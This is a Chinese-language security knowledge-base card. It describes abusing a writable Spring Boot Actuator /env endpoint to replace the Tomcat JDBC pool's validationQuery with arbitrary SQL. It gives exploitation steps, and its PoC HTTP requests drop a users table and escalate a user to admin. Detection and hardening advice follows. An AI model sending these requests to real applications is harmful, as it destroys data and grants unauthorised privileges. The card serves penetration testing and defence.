---
id: web-java-framework-spring-actuator-env-tomcat-validationquery-arbitrary-sql
title: Spring Boot Actuator env 写 spring.datasource.tomcat.validationQuery：Tomcat JDBC 池连接校验查询被替换为任意 SQL，对当前数据库执行增删改
type: scenario
domain: web
path: web/java/framework/spring
technique: actuator-env-tomcat-validationquery-arbitrary-sql
tags:
- java
- spring
- spring-boot
- actuator
- tomcat
- jdbc
- datasource
- sql
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1357
  verified_at: '2026-12-17T10:49:45+08:00'
  notes: 已对照原文全文与 3 张截图核对：Spring Cloud 在 classpath 时 /env 可写并重绑定 @ConfigurationProperties 的思路、spring.datasource.tomcat.validationQuery 写入任意 SQL（insert/update/delete）、1.x 表单 POST /env、2.x JSON 与 /actuator 前缀差异均与原文一致；PoC 的 POST /env 表单（Content-Length 57）与 200 回显 drop table users 与截图一致；已注明原文无数据库侧执行结果截图。--force 入库理由成立：与既有 spring.datasource.url + /refresh 的 MySQL autoDeserialize 卡及 Hikari connection-test-query 卡为不同属性/不同 sink。原文未声明受影响版本区间（1-1.4 端点未授权等仅为版本行为说明），affected_versions 保持省略；CVE 无；无来源/URL/比赛名；未在本机复跑。
url: /docs/web/java/framework/spring/web-java-framework-spring-actuator-env-tomcat-validationquery-arbitrary-sql/
draft: false
kb_aliases:
- spring.datasource.tomcat.validationQuery
- Tomcat JDBC validationQuery SQL 执行
- Actuator env 任意 SQL
- 连接池校验查询替换
- validationQuery drop table
---

## 一句话结论

Spring Boot Actuator 的 `/env` 可写（Spring Cloud 在 classpath 时允许 POST 修改属性并重绑定 `@ConfigurationProperties` bean）且应用数据源使用 Tomcat JDBC 连接池时，把 `spring.datasource.tomcat.validationQuery` 改成任意 SQL（如 `drop table users`），连接池在连接校验/借出时会对当前数据库执行这段 SQL，形成对应用数据库的任意 INSERT/UPDATE/DELETE/DDL 执行。

## 原理

- **`/env` 写属性**：Spring Boot 1.x 的 `/env`（2.x 为 `/actuator/env`）在引入 Spring Cloud 库时默认允许 POST 修改 Environment 属性，并对所有标注 `@ConfigurationProperties` 的 bean 重新绑定；可被控制的属性列表可从 `/configprops` 端点读出（原文表述：注释为 `@ConfigurationProperties` 的所有 bean 都可以被修改和重新绑定）。
- **`spring.datasource.tomcat.*` 绑定 Tomcat JDBC 池**：当数据源使用 Tomcat JDBC Pool（`org.apache.tomcat.jdbc.pool.DataSource`，Spring Boot 对 `spring.datasource.tomcat.*` 前缀做属性绑定）时，`validationQuery` 是连接池用于判断连接是否存活/有效的 SQL。
- **为什么能变成任意 SQL 执行**：连接池直接把 `validationQuery` 交给 JDBC `Statement` 执行，不做参数化或语句类型检查；它本是 `SELECT 1` 一类的探活语句，被 `/env` 改成 `INSERT/UPDATE/DELETE` 或 DDL 后，池在借出/校验连接时就会原样执行到当前数据库上。
- **格式差异**：1.x 用表单 `POST /env`（`application/x-www-form-urlencoded`，`key=value`）；2.x 用 JSON `POST /actuator/env`（`{"name":"...","value":"..."}`），结果一致。
- **原文验证程度**：原文截图仅展示 1.x 表单 POST `/env` 返回 200 并回显 `{"spring.datasource.tomcat.validationQuery":"drop table users"}`，未给出数据库侧执行结果截图；是否真正执行取决于目标连接池是否会因校验触发 validationQuery（testOnBorrow / testWhileIdle 等校验时机）。

## 触发条件

- `/env`（1.x）或 `/actuator/env`（2.x）未授权可写（原文前提：Spring Cloud Libraries 在 classpath）；`/configprops` 可读时便于确认属性名。
- 应用数据源是 Tomcat JDBC 连接池（`spring.datasource.tomcat.*` 生效，如 `spring.datasource.type=org.apache.tomcat.jdbc.pool.DataSource` 或 classpath 引入 tomcat-jdbc）。
- 连接池会执行 validationQuery（开启连接校验，如 `testOnBorrow`/`testWhileIdle`，或连接借出/空闲校验路径触发）。
- 数据库账号对目标语句（如 DROP/INSERT/UPDATE/DELETE）有相应权限。

## 利用步骤

1. 探测 `/env`（或 `/actuator/env`）可写；从 `/env`、`/configprops` 确认数据源为 Tomcat 池（存在 `spring.datasource.tomcat.*` 属性）。
2. 记录原 `spring.datasource.tomcat.validationQuery` 值（便于事后恢复）。
3. 1.x：`POST /env`（表单）写 `spring.datasource.tomcat.validationQuery=<任意 SQL>`；2.x：`POST /actuator/env`（JSON）写 `{"name":"spring.datasource.tomcat.validationQuery","value":"<任意 SQL>"}`。
4. 等待/触发连接池校验（空闲校验周期、访问会借出连接的接口等），SQL 在数据库执行。
5. 测试完成后把 `validationQuery` 恢复为原值（如 `SELECT 1`）。

## PoC

```http
POST /env HTTP/1.1
Host: 127.0.0.1:8090
Content-Type: application/x-www-form-urlencoded
Content-Length: 57

spring.datasource.tomcat.validationQuery=drop+table+users
```

响应回显：

```json
{"spring.datasource.tomcat.validationQuery":"drop table users"}
```

Spring Boot 2.x（JSON）：

```http
POST /actuator/env HTTP/1.1
Host: target:8080
Content-Type: application/json

{"name":"spring.datasource.tomcat.validationQuery","value":"update users set role='admin' where id=1"}
```

## 变体与关联

- 同类「连接池校验/测试 SQL 被 env 改写」：[[web-java-framework-spring-actuator-env-hikari-connection-test-query-h2-alias-rce]] 走 HikariCP 的 `connection-test-query` + H2 `CREATE ALIAS` 直接编译 Java 得 RCE；本卡是 Tomcat 池 `validationQuery` + 任意 DB 语句（不依赖 H2），属性前缀、连接池与 sink 均不同。
- 同族 Actuator env 写属性的其它 sink：[[web-java-framework-spring-actuator-restart-spring-datasource-data-h2-sql-rce]]（`spring.datasource.data` 远程 SQL）、[[web-java-framework-spring-actuator-env-datasource-url-mysql-jdbc-deserialization]]（`spring.datasource.url` → JDBC 反序列化）、[[web-java-framework-spring-actuator-env-tomcat-url-max-active-new-connection-jdbc]]（`spring.datasource.tomcat.url` + max-active）。
- 变体：其它连接池的校验/初始化 SQL 属性同理（Druid `validationQuery` / `connectionInitSqls`、Hikari `connection-test-query` 等），是否可执行多语句/DDL 取决于驱动与权限。
- 边界：`/env` 只读或需认证、数据源不是 Tomcat 池、连接池未启用校验、DB 账号无 DDL/DML 权限时，该链不成立或影响受限。

## 检测与防御

- 检测：`/env`、`/actuator/env` 出现 `spring.datasource.tomcat.validationQuery` 写入且值不是简单 `SELECT 1`/`SELECT 1 FROM DUAL`；随后数据库出现异常 DDL/DML、告警或业务数据异常。
- 防御：Actuator 的 env 端点必须鉴权并默认不暴露（`management.endpoints.web.exposure.include` 只保留 health/info）；禁止 env POST；生产环境属性基线由配置中心统一下发，不接受运行时改数据源池参数。
- 加固：连接池的 validationQuery 仅允许固定探活语句（白名单/硬编码）；数据库应用账号最小权限（不给 DDL/DROP）。
- 审计：Actuator 访问日志中对 `validationQuery`、`spring.datasource` 等关键字的写入做告警。
